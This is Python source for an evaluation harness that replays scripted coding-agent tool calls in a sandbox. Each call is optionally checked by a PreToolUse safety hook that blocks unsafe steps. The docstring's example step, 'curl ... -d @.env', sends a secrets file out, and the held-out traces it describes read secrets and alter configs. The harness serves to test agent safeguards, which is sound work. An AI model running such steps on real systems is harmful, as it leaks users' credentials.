"""Typed scripted agent: runs a fixed list of typed tool calls.

Where `scripted.py` runs one bash script split on `#@step` (every step a Bash
call), this agent runs a list of steps that each name a tool the way a real
coding agent emits it -- Bash, Read, Write or Edit -- and carries that tool's
input. This is what the held-out trace set needs: a trace there is a sequence of
mixed tool calls (read a secret, write a file, edit a config, run a command),
not a single bash blob.

With `claustra=True`, every step is first sent to `claustra-hook` as a
PreToolUse payload *for that step's own tool* (so a Write to a protected path is
judged as a file write, a Read of a secret taints the session, a Bash command is
judged as a command). A deny or ask verdict skips the step, the way the agent
would. The off (no-hook) run executes every step so the outcome graders can see
whether the unsafe path actually lands.

Step shape (all string fields may contain {{vars}}, rendered before we see them):

    {"tool": "Bash",  "command": "curl ... -d @.env"}
    {"tool": "Read",  "file_path": ".env"}
    {"tool": "Write", "file_path": "x.sh", "content": "..."}
    {"tool": "Edit",  "file_path": "cfg", "old_string": "a", "new_string": "b"}

`file_path` is resolved relative to /workspace, with a leading ~ meaning the
agent's home and a leading / kept absolute.
"""

from __future__ import annotations

import base64
import json
import shlex
import time
import uuid

from runner.agents.base import AgentResult, utcnow

HOOK = "/opt/claustra/bin/claustra-hook"
AGENT_HOME = "/home/agent"


def resolve_path(file_path: str) -> str:
    """A trace's file_path to an absolute container path (cwd is /workspace)."""
    p = file_path.strip()
    if p.startswith("~"):
        return AGENT_HOME + p[1:]
    if p.startswith("/"):
        return p
    if p.startswith("./"):
        p = p[2:]
    return "/workspace/" + p


def step_payload(step: dict) -> tuple[str, dict]:
    """The (tool_name, tool_input) a real agent would send for this step."""
    tool = step.get("tool") or step.get("type") or "Bash"
    if tool == "Bash":
        return "Bash", {"command": step.get("command", ""),
                        "description": step.get("description", "held-out trace step")}
    if tool in ("Read", "NotebookRead"):
        return tool, {"file_path": step["file_path"]}
    if tool in ("Write", "NotebookEdit"):
        return tool, {"file_path": step["file_path"], "content": step.get("content", "")}
    if tool in ("Edit", "MultiEdit"):
        return tool, {"file_path": step["file_path"],
                      "old_string": step.get("old_string", ""),
                      "new_string": step.get("new_string", "")}
    raise ValueError(f"unknown step tool {tool!r}")


class TypedScriptedAgent:
    name = "typed-scripted"

    def __init__(self, steps: list[dict], claustra: bool = False, step_timeout: float = 120,
                 agent_format: str = "claude") -> None:
        self.steps = steps
        self.claustra = claustra
        self.step_timeout = step_timeout
        self.agent_format = agent_format
        self.session_id = "typed-" + uuid.uuid4().hex[:12]
        self.env: dict | None = None

    def version(self, sandbox) -> str:  # noqa: ANN001
        return "typed-scripted-1"

    def _hook(self, sandbox, tool_name: str, tool_input: dict) -> tuple[str, str, float]:  # noqa: ANN001
        payload = {
            "session_id": self.session_id,
            "transcript_path": "/tmp/typed-transcript.jsonl",
            "cwd": "/workspace",
            "hook_event_name": "PreToolUse",
            "permission_mode": "bypassPermissions",
            "tool_name": tool_name,
            "tool_input": tool_input,
            "tool_use_id": "toolu_" + uuid.uuid4().hex[:16],
        }
        cmd = HOOK if self.agent_format == "claude" else f"{HOOK} --agent {self.agent_format}"
        t0 = time.monotonic()
        proc = sandbox.exec(cmd, input_bytes=json.dumps(payload).encode(), timeout=60)
        elapsed = time.monotonic() - t0
        out = proc.stdout.decode(errors="replace").strip()
        decision, reason = "allow", ""
        if out:
            try:
                reply = json.loads(out)
                hso = reply.get("hookSpecificOutput", {})
                decision = hso.get("permissionDecision", "allow")
                reason = hso.get("permissionDecisionReason", "")
            except json.JSONDecodeError:
                decision, reason = "error", out[:500]
        if proc.returncode == 2:
            decision, reason = "deny", proc.stderr.decode(errors="replace")[:500]
        return decision, reason, elapsed

    def _apply(self, sandbox, tool_name: str, tool_input: dict, remaining: float):  # noqa: ANN001, ANN201
        """Perform the step's side effect in the sandbox (as the agent's tool
        would), so the off-run and any allowed on-run produce real state."""
        env = dict(self.env or {})
        if tool_name == "Bash":
            path = f"/tmp/cb_typed_{uuid.uuid4().hex[:8]}.sh"
            sandbox.write_file(path, (tool_input["command"] + "\n").encode(), mode="755")
            return sandbox.exec(f"bash {path}", env=env or None, timeout=remaining)
        fp = resolve_path(tool_input["file_path"])
        if tool_name in ("Read", "NotebookRead"):
            return sandbox.exec(f"cat -- {shlex.quote(fp)}", env=env or None, timeout=remaining)
        if tool_name in ("Write", "NotebookEdit"):
            sandbox.write_file(fp, tool_input.get("content", "").encode(), mode="644")
            return sandbox.exec("true", timeout=remaining)
        # Edit / MultiEdit: literal first-occurrence replacement, like Claude's
        # Edit tool. old/new go through the env as base64 so any bytes survive.
        old_b = base64.b64encode(tool_input.get("old_string", "").encode()).decode()
        new_b = base64.b64encode(tool_input.get("new_string", "").encode()).decode()
        prog = (
            "import base64,os,sys\n"
            "p=sys.argv[1]\n"
            "old=base64.b64decode(os.environ['CB_OLD']).decode()\n"
            "new=base64.b64decode(os.environ['CB_NEW']).decode()\n"
            "s=open(p,encoding='utf-8').read()\n"
            "if old and old not in s: sys.exit(3)\n"
            "open(p,'w',encoding='utf-8').write(s.replace(old,new,1) if old else s+new)\n"
        )
        prog_path = f"/tmp/cb_edit_{uuid.uuid4().hex[:8]}.py"
        sandbox.write_file(prog_path, prog.encode(), mode="755")
        return sandbox.exec(f"python3 {prog_path} {shlex.quote(fp)}",
                            env={**env, "CB_OLD": old_b, "CB_NEW": new_b}, timeout=remaining)

    def run(self, sandbox, task_text: str, timeout: float,
            env: dict | None = None) -> AgentResult:  # noqa: ANN001
        self.env = env
        transcript: list[dict] = [{"ts": utcnow(), "event": {"type": "task", "text": task_text}}]
        deadline = time.monotonic() + timeout
        blocked = 0
        for i, step in enumerate(self.steps):
            if time.monotonic() > deadline:
                transcript.append({"ts": utcnow(), "event": {"type": "timeout"}})
                return AgentResult(transcript, "timeout", {}, None, cli_version="typed-scripted-1")
            tool_name, tool_input = step_payload(step)
            call_id = f"step-{i}"
            transcript.append({"ts": utcnow(), "event": {"type": "tool_use", "id": call_id,
                                                          "tool": tool_name, "input": tool_input}})
            if self.claustra:
                decision, reason, hook_s = self._hook(sandbox, tool_name, tool_input)
                transcript.append({"ts": utcnow(), "event": {"type": "hook", "id": call_id,
                                                              "decision": decision, "reason": reason,
                                                              "hook_seconds": round(hook_s, 4)}})
                if decision in ("deny", "ask"):
                    blocked += 1
                    transcript.append({"ts": utcnow(), "event": {"type": "tool_result", "id": call_id,
                                                                  "blocked": True, "exit_code": None,
                                                                  "output": reason}})
                    continue
            remaining = max(1.0, min(self.step_timeout, deadline - time.monotonic()))
            proc = self._apply(sandbox, tool_name, tool_input, remaining)
            transcript.append({"ts": utcnow(), "event": {
                "type": "tool_result", "id": call_id, "blocked": False, "exit_code": proc.returncode,
                "output": (proc.stdout + proc.stderr).decode(errors="replace")[-8000:],
            }})
        transcript.append({"ts": utcnow(), "event": {"type": "done", "blocked_steps": blocked}})
        return AgentResult(transcript, "completed", {"cost_usd": 0.0}, 0, cli_version="typed-scripted-1",
                           model="typed-scripted")
